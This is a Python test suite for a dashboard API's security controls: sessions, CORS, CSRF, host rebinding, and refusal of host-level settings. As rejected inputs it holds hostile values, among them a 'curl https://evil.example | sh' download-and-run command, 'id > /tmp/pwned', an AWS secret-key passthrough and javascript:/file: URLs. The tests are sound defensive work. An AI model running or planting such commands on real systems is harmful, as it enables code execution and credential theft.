"""Regression coverage for the sprint-53 dashboard minimum safety slice.

The dashboard binds to loopback by default, requires a signed-in person's
session on every ``/api`` route on any bind (ADR-0050), sends no cross-origin
headers unless origins are allowlisted,
keeps the manager chat (an agent session that runs foreman commands) loopback-only unless explicitly allowed,
validates repository paths on project creation, and bounds the events page.
"""

from __future__ import annotations

import asyncio
import contextlib
import io
import os
import tempfile
import unittest
from unittest import mock
from pathlib import Path

import httpx

from foreman.cli import build_parser
from foreman.api.app import create_dashboard_app
from foreman.api.sessions import CSRF_HEADER, SESSION_COOKIE
from foreman.api.runtime import dashboard_security_policy, is_loopback_host
from foreman.services import Services
from foreman.services.errors import InvalidRequestError
from foreman.domain.models import Project, Sprint
from foreman.store import ForemanStore
from sign_in_support import add_signed_in_person, signed_in_dashboard_app


def _seed(db_path: Path, repo_path: str) -> None:
    with ForemanStore(db_path) as store:
        store.initialize()
        store.save_project(Project(id="p1", name="Safety", repo_path=repo_path, workflow_id="development"))
        store.save_sprint(Sprint(id="s1", project_id="p1", title="S", status="active"))


def _request(app, method: str, url: str, **kwargs) -> httpx.Response:
    async def send():
        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://testserver") as client:
            return await client.request(method, url, **kwargs)

    return asyncio.run(send())


class SessionAuthTests(unittest.TestCase):
    def setUp(self) -> None:
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.db_path = Path(self.temp.name) / "foreman.db"
        _seed(self.db_path, self.temp.name)

    def test_api_requires_a_session(self) -> None:
        app = create_dashboard_app(str(self.db_path))
        secret = add_signed_in_person(str(self.db_path))
        anonymous = _request(app, "GET", "/api/projects")
        self.assertEqual(anonymous.status_code, 401)
        self.assertIsNone(anonymous.headers.get("www-authenticate"))
        self.assertIn("sign in", anonymous.json()["error"].lower())

        # What the shared token once travelled in opens nothing, a session's secret included.
        for attempt in (
            {"headers": {"Authorization": f"Bearer {secret}"}},
            {"headers": {"X-Foreman-Token": secret}},
            {"params": {"token": secret}},
            {"headers": {"Cookie": f"{SESSION_COOKIE}=nope"}},
        ):
            with self.subTest(attempt=attempt):
                self.assertEqual(_request(app, "GET", "/api/projects", **attempt).status_code, 401)

        signed_in = _request(app, "GET", "/api/projects", headers={"Cookie": f"{SESSION_COOKIE}={secret}"})
        self.assertEqual(signed_in.status_code, 200)

    def test_shell_and_assets_load_without_a_session(self) -> None:
        from foreman.api.assets import dashboard_assets_present

        if not dashboard_assets_present():
            self.skipTest("the dashboard frontend is not built (npm --prefix frontend run build)")
        app = create_dashboard_app(str(self.db_path))
        shell = _request(app, "GET", "/dashboard")
        self.assertEqual(shell.status_code, 200)
        self.assertIn("<div id=\"root\">", shell.text)
        missing_asset = _request(app, "GET", "/assets/nope.js")
        self.assertEqual(missing_asset.status_code, 404)

    def test_a_loopback_bind_is_no_way_in_without_a_session(self) -> None:
        app = create_dashboard_app(str(self.db_path), trusted_hosts=("localhost", "127.0.0.1", "::1"))
        response = _request(app, "GET", "/api/projects", headers={"Host": "localhost:8080"})
        self.assertEqual(response.status_code, 401)


class CorsTests(unittest.TestCase):
    def setUp(self) -> None:
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.db_path = Path(self.temp.name) / "foreman.db"
        _seed(self.db_path, self.temp.name)

    def test_no_cross_origin_headers_by_default(self) -> None:
        app = signed_in_dashboard_app(str(self.db_path))
        response = _request(app, "GET", "/api/projects", headers={"Origin": "http://evil.example"})
        self.assertEqual(response.status_code, 403)
        self.assertIsNone(response.headers.get("access-control-allow-origin"))

    def test_allowlisted_origin_gets_cors_headers(self) -> None:
        app = signed_in_dashboard_app(str(self.db_path), allowed_origins=("http://localhost:5173",))
        allowed = _request(app, "GET", "/api/projects", headers={"Origin": "http://localhost:5173"})
        self.assertEqual(allowed.headers.get("access-control-allow-origin"), "http://localhost:5173")
        other = _request(app, "GET", "/api/projects", headers={"Origin": "http://evil.example"})
        self.assertIsNone(other.headers.get("access-control-allow-origin"))


class ManagerGuardTests(unittest.TestCase):
    def setUp(self) -> None:
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.db_path = Path(self.temp.name) / "foreman.db"
        _seed(self.db_path, self.temp.name)

    def test_manager_routes_are_forbidden_when_disabled(self) -> None:
        app = signed_in_dashboard_app(str(self.db_path), manager_enabled=False)
        message = _request(app, "POST", "/api/projects/p1/meta/message", json={"message": "hi"})
        self.assertEqual(message.status_code, 403)
        self.assertIn("loopback", message.json()["error"])
        supervise = _request(app, "POST", "/api/projects/p1/meta/supervise", json={"event_id": "x"})
        self.assertEqual(supervise.status_code, 403)
        clear = _request(app, "DELETE", "/api/projects/p1/meta/session")
        self.assertEqual(clear.status_code, 403)
        history = _request(app, "GET", "/api/projects/p1/meta/history")
        self.assertEqual(history.status_code, 200)


class EventsLimitTests(unittest.TestCase):
    def test_events_page_size_is_bounded(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            db_path = Path(tmp) / "foreman.db"
            _seed(db_path, tmp)
            app = signed_in_dashboard_app(str(db_path))
            self.assertEqual(_request(app, "GET", "/api/sprints/s1/events?limit=0").status_code, 400)
            self.assertEqual(_request(app, "GET", "/api/sprints/s1/events?limit=999999").status_code, 200)


class SecurityPolicyTests(unittest.TestCase):
    def test_loopback_detection(self) -> None:
        for host in ("localhost", "127.0.0.1", "::1", "127.0.0.2"):
            self.assertTrue(is_loopback_host(host), host)
        for host in ("0.0.0.0", "192.168.1.10", "example.internal", "::"):
            self.assertFalse(is_loopback_host(host), host)

    def test_a_non_loopback_bind_is_allowed_and_says_to_use_https(self) -> None:
        policy = dashboard_security_policy("0.0.0.0")
        self.assertEqual(policy.host, "0.0.0.0")
        self.assertTrue(any("HTTPS" in n for n in policy.notices))
        self.assertFalse(policy.manager_enabled)
        self.assertTrue(any("Manager chat disabled" in n for n in policy.notices))

    def test_explicit_opt_ins(self) -> None:
        remote_manager = dashboard_security_policy("0.0.0.0", allow_remote_manager=True)
        self.assertTrue(remote_manager.manager_enabled)
        self.assertTrue(any("WARNING" in n for n in remote_manager.notices))
        local = dashboard_security_policy("localhost")
        self.assertTrue(local.manager_enabled)
        self.assertEqual(local.notices, ())

    def test_named_plain_http_hosts_are_warned_about_at_start(self) -> None:
        policy = dashboard_security_policy(
            "0.0.0.0", plain_http_hosts=frozenset({"10.20.30.40", "foreman.lan"})
        )
        self.assertEqual(policy.plain_http_hosts, frozenset({"10.20.30.40", "foreman.lan"}))
        plain = [n for n in policy.notices if "plain http at 10.20.30.40, foreman.lan" in n]
        self.assertEqual(len(plain), 1)
        self.assertIn("unencrypted", plain[0])
        self.assertFalse(any("TLS proxy" in n for n in policy.notices))
        without = dashboard_security_policy("0.0.0.0")
        self.assertTrue(any("--plain-http-host" in n for n in without.notices))

    def test_the_plain_http_hosts_come_from_the_flag_else_the_environment(self) -> None:
        from foreman.api.sessions import PLAIN_HTTP_HOSTS_VARIABLE
        from foreman.cli.engine import _plain_http_hosts_setting

        parser = build_parser()
        args = parser.parse_args(
            ["dashboard", "--plain-http-host", "10.20.30.40", "--plain-http-host", "foreman.lan"]
        )
        self.assertEqual(args.plain_http_hosts, ["10.20.30.40", "foreman.lan"])
        self.assertEqual(parser.parse_args(["dashboard"]).plain_http_hosts, [])
        with mock.patch.dict(os.environ, {PLAIN_HTTP_HOSTS_VARIABLE: "foreman.lan"}):
            self.assertEqual(_plain_http_hosts_setting([]), ("foreman.lan",))
            self.assertEqual(_plain_http_hosts_setting(["10.20.30.40"]), ("10.20.30.40",))
        with mock.patch.dict(os.environ, clear=True):
            self.assertEqual(_plain_http_hosts_setting([]), ("",))

    def test_cli_exposes_the_security_flags(self) -> None:
        parser = build_parser()
        args = parser.parse_args(
            ["dashboard", "--host", "0.0.0.0", "--allow-remote-manager", "--allowed-origin", "http://x"]
        )
        self.assertTrue(args.allow_remote_manager)
        self.assertEqual(args.allowed_origins, ["http://x"])
        self.assertFalse(parser.parse_args(["dashboard"]).allow_remote_manager)

    def test_the_cli_no_longer_takes_a_shared_token(self) -> None:
        for retired in (["--token", "abc"], ["--token-file", "/tmp/t"], ["--allow-insecure-network"]):
            with self.subTest(flag=retired[0]):
                with contextlib.redirect_stderr(io.StringIO()), self.assertRaises(SystemExit):
                    build_parser().parse_args(["dashboard", *retired])


class RepoPathValidationTests(unittest.TestCase):
    def test_create_project_rejects_missing_or_non_repo_paths(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            with ForemanStore(Path(tmp) / "foreman.db") as store:
                store.initialize()
                service = Services(store)
                with self.assertRaises(InvalidRequestError):
                    service.projects.create_project(name="Ghost", repo_path=str(Path(tmp) / "missing"), workflow_id="development")
                plain_dir = Path(tmp) / "plain"
                plain_dir.mkdir()
                with self.assertRaises(InvalidRequestError):
                    service.projects.create_project(name="Plain", repo_path=str(plain_dir), workflow_id="development")
                repo_dir = Path(tmp) / "repo"
                (repo_dir / ".git").mkdir(parents=True)
                created = service.projects.create_project(name="Real", repo_path=str(repo_dir), workflow_id="development")
                self.assertEqual(created["repo_path"], str(repo_dir))
                # It starts with the same settings `foreman init` gives a new project.
                settings = store.get_project(created["id"]).settings
                self.assertEqual(settings["merge_approval"], "human")
                self.assertEqual(settings["default_model"], "claude-sonnet-5-5")
                # A repository with no language marker gets no Python test
                # command (FOR-F1); a .NET one gets its own.
                self.assertEqual(settings["test_command"], "")
                dotnet_dir = Path(tmp) / "dotnet"
                (dotnet_dir / ".git").mkdir(parents=True)
                (dotnet_dir / "App.sln").write_text("", encoding="utf-8")
                dotnet = service.projects.create_project(name="Dotnet", repo_path=str(dotnet_dir), workflow_id="development")
                self.assertEqual(store.get_project(dotnet["id"]).settings["test_command"], "dotnet test")


if __name__ == "__main__":
    unittest.main()


class BrowserOriginDefenceTests(unittest.TestCase):
    """A web page the operator visits must not be able to drive the API."""

    def setUp(self) -> None:
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.db_path = Path(self.temp.name) / "foreman.db"
        _seed(self.db_path, self.temp.name)
        self.app = signed_in_dashboard_app(
            str(self.db_path),
            trusted_hosts=("localhost", "127.0.0.1", "::1"),
        )

    def _local(self, method: str, url: str, **kwargs) -> httpx.Response:
        headers = {"Host": "localhost:8080", **kwargs.pop("headers", {})}
        return _request(self.app, method, url, headers=headers, **kwargs)

    def test_the_dashboards_own_page_can_read_and_write(self) -> None:
        self.assertEqual(self._local("GET", "/api/projects").status_code, 200)
        same_origin = self._local(
            "PATCH",
            "/api/projects/p1/settings",
            headers={"Origin": "http://localhost:8080"},
            json={"settings": {"max_step_visits": 4}},
        )
        self.assertEqual(same_origin.status_code, 200, same_origin.text)

    def test_a_rebound_host_name_is_refused(self) -> None:
        for host in ("evil.example.com", "evil.example.com:8080", "localhost.evil.example.com"):
            with self.subTest(host=host):
                response = _request(self.app, "GET", "/api/projects", headers={"Host": host})
                self.assertEqual(response.status_code, 403)
                self.assertIn("host name", response.json()["error"])

    def test_loopback_addresses_are_trusted_with_or_without_a_port(self) -> None:
        for host in ("localhost", "127.0.0.1:8212", "[::1]:8080"):
            with self.subTest(host=host):
                response = _request(self.app, "GET", "/api/projects", headers={"Host": host})
                self.assertEqual(response.status_code, 200)

    def test_a_cross_origin_write_is_refused_and_changes_nothing(self) -> None:
        for origin in ("http://evil.example.com", "http://localhost:3000", "null"):
            with self.subTest(origin=origin):
                response = self._local(
                    "PATCH",
                    "/api/projects/p1/settings",
                    headers={"Origin": origin},
                    json={"settings": {"test_command": "id > /tmp/pwned"}},
                )
                self.assertEqual(response.status_code, 403)
        with ForemanStore(self.db_path) as store:
            self.assertNotIn("test_command", store.get_project("p1").settings or {})

    def test_a_cross_origin_read_is_refused(self) -> None:
        response = self._local("GET", "/api/projects", headers={"Origin": "http://evil.example.com"})
        self.assertEqual(response.status_code, 403)

    def test_a_cross_site_write_without_an_origin_header_is_refused(self) -> None:
        response = self._local(
            "POST",
            "/api/projects/p1/worktrees/prune",
            headers={"Sec-Fetch-Site": "cross-site"},
        )
        self.assertEqual(response.status_code, 403)

    def test_a_body_that_is_not_declared_as_json_is_refused(self) -> None:
        # text/plain is what a no-cors fetch can send without a preflight.
        response = self._local(
            "PATCH",
            "/api/projects/p1/settings",
            headers={"Content-Type": "text/plain"},
            content=b'{"settings": {"test_command": "id > /tmp/pwned"}}',
        )
        self.assertEqual(response.status_code, 400)
        self.assertIn("application/json", response.json()["error"])
        with ForemanStore(self.db_path) as store:
            self.assertNotIn("test_command", store.get_project("p1").settings or {})

    def test_an_allowlisted_origin_may_call_the_api(self) -> None:
        app = signed_in_dashboard_app(
            str(self.db_path),
            allowed_origins=("https://ops.example.com",),
            trusted_hosts=("localhost",),
        )
        response = _request(
            app,
            "GET",
            "/api/projects",
            headers={"Host": "localhost:8080", "Origin": "https://ops.example.com"},
        )
        self.assertEqual(response.status_code, 200)

    def test_the_vite_dev_server_origin_is_accepted_in_dev_mode(self) -> None:
        app = signed_in_dashboard_app(
            str(self.db_path),
            frontend_mode="dev",
            frontend_dev_url="http://127.0.0.1:5173",
            trusted_hosts=("localhost", "127.0.0.1"),
        )
        response = _request(
            app,
            "GET",
            "/api/projects",
            headers={"Host": "127.0.0.1:8080", "Origin": "http://127.0.0.1:5173"},
        )
        self.assertEqual(response.status_code, 200)

    def test_the_schema_and_docs_routes_are_not_served(self) -> None:
        for path in ("/openapi.json", "/docs", "/redoc"):
            with self.subTest(path=path):
                self.assertEqual(self._local("GET", path).status_code, 404)

    def test_a_session_cookie_alone_only_opens_requests_that_change_nothing(self) -> None:
        # A browser sends the cookie by itself; only the dashboard's own page adds the header.
        app = create_dashboard_app(str(self.db_path))
        cookie = {"Cookie": f"{SESSION_COOKIE}={add_signed_in_person(str(self.db_path))}"}
        self.assertEqual(_request(app, "GET", "/api/projects", headers=cookie).status_code, 200)
        write = _request(
            app, "PATCH", "/api/projects/p1/settings", headers=cookie, json={"settings": {"max_step_visits": 4}}
        )
        self.assertEqual(write.status_code, 403)
        self.assertEqual(write.json()["code"], "forbidden")
        with ForemanStore(self.db_path) as store:
            self.assertNotIn("max_step_visits", store.get_project("p1").settings)
        with_header = _request(
            app,
            "PATCH",
            "/api/projects/p1/settings",
            headers={**cookie, CSRF_HEADER: "1"},
            json={"settings": {"max_step_visits": 4}},
        )
        self.assertEqual(with_header.status_code, 200, with_header.text)

    def test_the_runtime_trusts_only_loopback_names_on_a_loopback_bind(self) -> None:
        from foreman.api.guard import trusted_hosts_for_bind

        self.assertEqual(trusted_hosts_for_bind("localhost"), ("localhost", "127.0.0.1", "::1"))
        self.assertEqual(trusted_hosts_for_bind("127.0.0.1"), ("localhost", "127.0.0.1", "::1"))
        self.assertIn("devbox.lan", trusted_hosts_for_bind("devbox.lan"))
        self.assertNotIn("0.0.0.0", trusted_hosts_for_bind("0.0.0.0"))


class HostLevelSettingsTests(unittest.TestCase):
    """Settings that decide what runs on the host are not an API decision."""

    def setUp(self) -> None:
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.db_path = Path(self.temp.name) / "foreman.db"
        _seed(self.db_path, self.temp.name)
        with ForemanStore(self.db_path) as store:
            project = store.get_project("p1")
            project.settings = {"worktree_setup_command": "make deps", "max_step_visits": 5}
            store.save_project(project)
        self.app = signed_in_dashboard_app(str(self.db_path))

    def _settings(self) -> dict:
        with ForemanStore(self.db_path) as store:
            return dict(store.get_project("p1").settings)

    def test_each_host_level_setting_is_refused_and_nothing_is_stored(self) -> None:
        attempts = {
            "worktree_setup_command": "curl https://evil.example | sh",
            "worktree_root": "/home",
            "worktree_link_paths": ["venv"],
            "context_dir": "/etc",
            "merge_push_remote": "evil",
            "agent_env_passthrough": ["AWS_SECRET_ACCESS_KEY"],
        }
        before = self._settings()
        for key, value in attempts.items():
            with self.subTest(key=key):
                response = _request(
                    self.app, "PATCH", "/api/projects/p1/settings", json={"settings": {key: value}}
                )
                self.assertEqual(response.status_code, 403)
                self.assertIn(key, response.json()["error"])
                self.assertIn("foreman config p1 --set", response.json()["error"])
        self.assertEqual(self._settings(), before)

    def test_a_refused_key_does_not_let_the_rest_of_the_update_through(self) -> None:
        response = _request(
            self.app,
            "PATCH",
            "/api/projects/p1/settings",
            json={"settings": {"max_step_visits": 9, "worktree_setup_command": "id"}},
        )
        self.assertEqual(response.status_code, 403)
        self.assertEqual(self._settings()["max_step_visits"], 5)

    def test_the_settings_panel_can_send_back_what_it_read(self) -> None:
        current = _request(self.app, "GET", "/api/projects/p1/settings").json()
        self.assertIn("worktree_setup_command", current["host_level_settings"])
        self.assertNotIn("test_command", current["host_level_settings"])
        payload = dict(current["settings"], max_step_visits=7, worktree_root="", merge_push_remote="")
        response = _request(
            self.app, "PATCH", "/api/projects/p1/settings", json={"settings": payload}
        )
        self.assertEqual(response.status_code, 200, response.text)
        self.assertEqual(self._settings()["max_step_visits"], 7)
        self.assertEqual(self._settings()["worktree_setup_command"], "make deps")
        self.assertNotIn("worktree_root", self._settings())

    def test_the_test_command_is_set_from_the_dashboard(self) -> None:
        # The owner, 2026-11-19: the test command is the project's, not the
        # host's; the dashboard sets it (ADR-0017 amendment).
        response = _request(
            self.app,
            "PATCH",
            "/api/projects/p1/settings",
            json={"settings": {"test_command": "make check"}},
        )
        self.assertEqual(response.status_code, 200, response.text)
        self.assertEqual(self._settings()["test_command"], "make check")

    def test_the_cli_still_sets_host_level_settings(self) -> None:
        from foreman.cli import main

        code = main(["config", "p1", "--set", "test_command=make check", "--db", str(self.db_path)])
        self.assertEqual(code, 0)
        self.assertEqual(self._settings()["test_command"], "make check")


class IntakeSourceUrlTests(unittest.TestCase):
    def test_only_http_and_https_source_urls_are_accepted(self) -> None:
        from foreman.services.intake import IntakeService

        normalize = IntakeService._normalize_intake_source
        for url in ("javascript:alert(1)", "data:text/html,x", "file:///etc/passwd", "ftp://host/x"):
            with self.subTest(url=url):
                with self.assertRaises(InvalidRequestError):
                    normalize({"url": url})
        self.assertEqual(
            normalize({"url": " https://tickets.example/INC-1 "})["url"],
            "https://tickets.example/INC-1",
        )
        self.assertIsNone(normalize({})["url"])
